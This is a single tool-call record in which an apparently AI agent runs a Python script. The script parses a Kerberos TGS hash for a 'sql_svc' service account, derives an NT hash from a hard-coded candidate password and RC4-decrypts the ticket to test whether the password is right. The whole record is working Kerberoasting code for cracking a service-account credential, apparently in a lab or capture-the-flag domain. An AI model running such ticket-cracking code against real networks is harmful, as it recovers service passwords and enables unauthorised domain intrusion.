# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","command":"python3 - \u003c\u003c'PY'\nfrom Crypto.Hash import MD4\nfrom Crypto.Cipher import ARC4\nline=[l for l in open('/tmp/north_tgs.txt') if 'sql_svc' in l][0].strip()\np=line.split('$')\nprint('fields:', [(i, (v[:40]+'...') if len(v)\u003e40 else v) for i,v in enumerate(p)])\ncs=bytes.fromhex(p[6]); ct=bytes.fromhex(p[7])\nprint('checksum len', len(cs), 'cipher len', len(ct))\nh=MD4.new(); h.update('YouWillNotKerboroast1ngMeeeeee'.encode('utf-16le')); key=h.digest()\nprint('nt hash', key.hex())\nfor name,data in [('cipher-only', ct), ('checksum+cipher', cs+ct)]:\n    pt=ARC4.new(key).decrypt(data)\n    print(name, 'head', pt[:8].hex())\n    # try to locate 0x63 start\n    idx=pt.find(b'\\x63')\n    print('   first 0x63 at', idx, pt[idx:idx+6].hex() if idx\u003e=0 else '')\nPY","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nfrom Crypto.Hash import MD4\nfrom Crypto.Cipher import ARC4\nline=[l for l in open('/tmp/north_tgs.txt') if 'sql_svc' in l][0].strip()\np=line.split('$')\nprint('fields:', [(i, (v[:40]+'...') if len(v)\u003e40 else v) for i,v in enumerate(p)])\ncs=bytes.fromhex(p[6]); ct=bytes.fromhex(p[7])\nprint('checksum len', len(cs), 'cipher len', len(ct))\nh=MD4.new(); h.update('YouWillNotKerboroast1ngMeeeeee'.encode('utf-16le')); key=h.digest()\nprint('nt hash', key.hex())\nfor name,data in [('cipher-only', ct), ('checksum+cipher', cs+ct)]:\n    pt=ARC4.new(key).decrypt(data)\n    print(name, 'head', pt[:8].hex())\n    idx=pt.find(b'\\x63')\n    print('   first 0x63 at', idx, pt[idx:idx+6].hex() if idx\u003e=0 else '')\nPY","timeout":120},"identifier":"debug_tgs_decrypt_variants"}
```

